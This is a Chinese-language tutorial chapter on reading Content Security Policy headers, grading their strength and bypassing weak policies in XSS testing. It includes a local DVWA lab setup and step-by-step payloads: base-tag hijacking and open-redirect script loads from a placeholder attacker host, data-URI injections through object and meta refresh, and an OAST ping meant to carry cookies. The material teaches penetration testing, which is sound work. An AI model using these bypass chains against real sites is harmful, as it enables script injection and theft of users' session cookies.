CSP
========================================

本节导学
----------------------------------------
- 学完能做到：在任意站点上读出真正生效的 CSP 策略，把它归入"强、弱、形同虚设"三档，并对弱策略给出可落地的绕过路径与证据。
- 前置知识：XSS 的三种类型与 HTML 解析上下文（见 ``xss/index``），同源与跨域嵌入规则（见 ``xss/sop``）。
- 在真实工作中的位置：CSP 是 XSS 的最后一道闸，也是众测与 SRC 里最容易被误判成"已修复"的机制。能读准 CSP 的强弱，直接决定你在一处注入点上还要不要再投入。

原理
----------------------------------------
CSP（Content Security Policy，内容安全策略）是一份由服务端下发的资源白名单。浏览器渲染页面前先读这份名单，之后所有加载脚本、样式、图片、字体、框架的请求都要拿 URL 去对照，不在名单上的直接拒绝，请求根本不会发出去。

类比：CSP 像写字楼的门禁白名单。员工卡（已经注入进去的那段 HTML）能进门，但"能进哪几间房、能开哪个柜子"由名单决定。名单写成"任意房间随便进"，等于没装门禁；名单写死"只允许打开某个带编号的抽屉"，才真正有效。

因果链：

1. 应用存在输出编码缺陷，攻击者能把字符串写进页面。
2. 注入成立后，浏览器在执行内联脚本前要查 ``script-src``。
3. 若 ``script-src`` 含 ``'unsafe-inline'``、通配符或过宽的可信域，脚本照常执行，CSP 等于零。
4. 即使名单收得很紧，只要 ``base-uri``、``object-src``、可信 CDN、仅报告模式留了口子，攻击者就不去破译名单，而是借用名单内的资源完成执行。

一句话判据：CSP 的强度不取决于"有没有这个头"，而取决于 ``script-src`` 里有没有 nonce 或 hash、有没有 ``'unsafe-inline'``。

分类与判断
----------------------------------------
按强制力度分三档，判据是"违规时浏览器拦不拦"：

- 强制模式：响应头 ``Content-Security-Policy``，违规请求被直接阻断。
- 仅报告模式：响应头 ``Content-Security-Policy-Report-Only``，违规只上报不阻断，对攻击者完全不设防，但会暴露站点打算上什么策略。
- 形同虚设：只有 ``report-uri`` 而没有有效指令，或策略写在 ``meta`` 里却排在注入点之后。判据是页面自身的内联脚本仍在照常执行。

按覆盖面分，判据是"缺哪条指令"：

- 只限 ``script-src``：图片、``object``、``base`` 全放开，可走 ``base`` 劫持与 ``object`` 加载 HTML。
- 限了脚本但留宽白名单：白名单域上存在 JSONP、上传、静态托管时，可以从可信域取回可执行内容。
- 全指令加 nonce：``script-src 'nonce-xxx' 'strict-dynamic'``，此时只剩 nonce 复用与可信域上的 script gadget 两条路。

常用指令与关键字速查：

- ``default-src``：兜底策略，未单独声明的资源类型都用它。
- ``script-src`` / ``style-src``：脚本与样式，XSS 攻防的主战场。
- ``img-src`` / ``media-src`` / ``font-src``：图片、音视频、字体。
- ``connect-src`` / ``frame-src`` / ``child-src``：请求目标与可嵌入的框架来源。
- ``object-src`` / ``base-uri`` / ``form-action``：插件类对象、``<base>`` 根 URL、表单提交目标，前两条不受 ``default-src`` 兜底。
- ``frame-ancestors`` / ``report-uri`` / ``report-to``：谁能嵌套本页，以及违规上报地址。

关键字：``'none'`` 全禁；``'self'`` 仅同源；``'unsafe-inline'`` 允许内联脚本与事件属性；``'unsafe-eval'`` 允许 ``eval`` 一类动态执行；``'nonce-<base64>'`` 允许标签上 nonce 匹配的脚本；``'sha256-<base64>'`` 允许 hash 匹配的代码块；``'strict-dynamic'`` 只信任脚本自己插入的脚本。

历史头名：Chrome 用 ``Content-Security-Policy``，Firefox 曾用 ``X-Content-Security-Policy``，WebKit 曾用 ``X-WebKit-CSP``，现在只需认第一个。多个同名头并存时，浏览器按最先出现的那个生效。

前置知识速查
----------------------------------------
读头。任何页面都能先用一条命令把策略捞出来：

::

    curl -sI http://TARGET/ | grep -i "content-security-policy"
    应看到：Content-Security-Policy: default-src 'self'; script-src 'self'

两种下发位置。头优先，``meta`` 只对当前文档有效，且必须出现在被注入点之前：

::

    <meta http-equiv="content-security-policy" content="script-src 'self'">
    <meta http-equiv="content-security-policy-report-only" content="script-src 'self'">

nonce 的正确形态。服务端每次响应生成新的随机值，并同步写进标签：

::

    Content-Security-Policy: script-src 'nonce-bm9uY2U='
    <script nonce="bm9uY2U=">console.log(1)</script>

环境准备
----------------------------------------
准备一个能改响应头的本地站点，把策略逐条试出来：

::

    docker run -d --name csp-lab -p PORT:80 vulnerables/web-dvwa

分步实操
----------------------------------------
Step 1：确认策略是否存在
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先看响应头，避免对没有 CSP 的站点讨论绕过。

::

    curl -sI http://TARGET/ | grep -i "content-security-policy"
    应看到：一行完整的策略，或完全没有输出

怎么判读：完全没有输出说明该站对 XSS 没有浏览器侧防护，直接回到注入本身；只有 ``-Report-Only`` 说明完全不阻断，可以当无 CSP 处理。

Step 2：逐条核对策略强度
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把策略抄下来，按"有没有 nonce/hash、有没有 unsafe-inline、有没有通配符"打三个勾。

::

    Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'; object-src 'none'

怎么判读：只要 ``script-src`` 出现 ``'unsafe-inline'``、``*``、``http:``、``https:`` 任一，普通 payload 即可执行。反过来看到 ``'nonce-...'`` 或 ``'sha256-...'``，才需要考虑绕过。

Step 3：用脚本证明拦截点
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：在注入点分别贴内联脚本与外部脚本，看控制台报哪条指令。

::

    <script>alert(document.domain)</script>
    <img src=x onerror=alert(document.domain)>

应看到：前者报 ``Refused to execute inline script``，后者报 ``Refused to load the image`` 或事件属性被拦。两条都报错说明策略确实在跑，此时才进入绕过。

Step 4：base-uri 缺失时的 base 劫持
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：策略用 nonce 保护内联脚本、但没写 ``base-uri`` 时，改根 URL 让相对路径脚本去攻击者那里取。

::

    <base href="http://ATTACKER_HOST/">
    <script nonce="correct value" src="/main.js"></script>

应看到：页面里原本相对路径加载的脚本改从 ``ATTACKER_HOST`` 请求，控制台不再报 CSP 违规。判读要点是"页面还存在至少一个相对路径的 ``<script src>``"，否则劫持不到。

Step 5：MIME Sniff 借道图片
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：策略禁跨站读脚本但允许读图片时，把 JS 内容存成图片后缀再当脚本引入。

::

    <script src="http://TARGET/upload/avatar.jpg"></script>

应看到：服务器返回的 ``Content-Type`` 不是 ``text/html`` 且缺少 ``X-Content-Type-Options: nosniff`` 时，浏览器会按内容猜成脚本并执行。判读时先 ``curl -I`` 看这两个头，全缺才值得尝试。

Step 6：302 跳转绕白名单
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：白名单只放行了某个域，就在该域上找一个可跳转的地址。

::

    <script src="http://trusted.example.com/redirect?url=http://ATTACKER_HOST/x.js"></script>

应看到：跳板域存在开放跳转且响应让浏览器跟随到攻击者域时脚本执行。这条路有两个硬限制：跳板必须在允许的域内，最终文件的 host 必须与允许域的 host 一致，跨 host 的跳转会被拦。

Step 7：iframe 与路径穿越制造无策略文档
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：找静态目录（css、js、img）下的响应，它们常常不带 CSP 头。

::

    <iframe src="http://TARGET/static/css/../../upload/x.html"></iframe>

应看到：frame 内文档自身没有 CSP，可在此文档里执行脚本，再用 ``parent`` 或 ``postMessage`` 影响外层页面。判读时对比静态目录与外层页面的响应头差异，``../`` 与 ``/%2e%2e%2f`` 都可能命中。

Step 8：剩余入口排队试
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：上面都不通时，按浏览器特性清单逐个试，不必一次全上。

::

    <meta http-equiv="refresh" content="0; url=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
    <object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></object>
    <link rel="import" href="http://ATTACKER_HOST/x.html">
    <a href="http://ATTACKER_HOST/" ping="http://OAST_DOMAIN/ping">click</a>

应看到：仅限制 ``script-src`` 而未限 ``object-src``、``navigate-to`` 时，前两条能执行；``ping`` 只在用户点击时把请求发到 OAST_DOMAIN。另外三条历史路径仍有效：可上传 SVG 时用恶意 SVG 越过同源限制；CSP 之上存在 CRLF 注入时可改写响应头本身；站点信任某 CDN 时可直接用该 CDN 上的静态资源。Angular 1.5.0 至 1.5.9 存在已知绕过，jQuery 的 ``document.write`` 结合 ``sourceMappingURL`` 也能带出 ``document.cookie``。

验证与判读
----------------------------------------
成功的判据有三条：payload 在响应或运行时 DOM 里原样出现；浏览器确实执行了它（弹窗，或 OAST_DOMAIN 收到带 Cookie 的请求）；执行上下文属于目标源。失败时先查三件事：策略是否在注入点之后才下发（``meta`` 位置错误或被注释包住）；被拦的是哪条指令（看控制台原文，别猜）；payload 是否根本没进 HTML（回到上下文判断，见 ``xss/index``）。

常见坑
----------------------------------------
- 只看 ``X-XSS-Protection`` 就当有防护。它是浏览器旧过滤器，与 CSP 无关，且现代浏览器已移除。
- 把 ``-Report-Only`` 当成拦截。它只上报，攻击照常成立。
- 见到 CSP 就放弃。先读 ``script-src``，弱策略的绕过成本往往低于重新找注入点。
- 忽略 ``base-uri`` 与 ``object-src``。这两条不受 ``default-src`` 兜底，是最常见的缺口。

练习
----------------------------------------
1. 用 ``curl -sI`` 收集三个不同站点的 CSP，按本节的四档分类，逐条写出判据。
2. 在本地搭一个 ``script-src 'self'`` 的页面，验证 base 劫持与 ``object`` 加载 data URI 两条路。
3. 综合题：目标策略为 ``default-src 'self'; script-src 'nonce-r4nd0m'; img-src *``，注入点位于 ``<body>`` 内。设计一条不需要 nonce 的执行链，并说明每一步的判据。

小结
----------------------------------------
CSP 是资源白名单，判强度只看 ``script-src`` 的形状；弱策略走 base 劫持、可信域、MIME 嗅探，强策略只剩 nonce 复用与 gadget。

参考链接
----------------------------------------
- `MDN: Content Security Policy <https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP>`_
- `content-security-policy.com <https://content-security-policy.com/>`_
- `Google CSP Evaluator <https://csp-evaluator.withgoogle.com/>`_
- `PortSwigger: CSP bypass <https://portswigger.net/web-security/cross-site-scripting/content-security-policy>`_
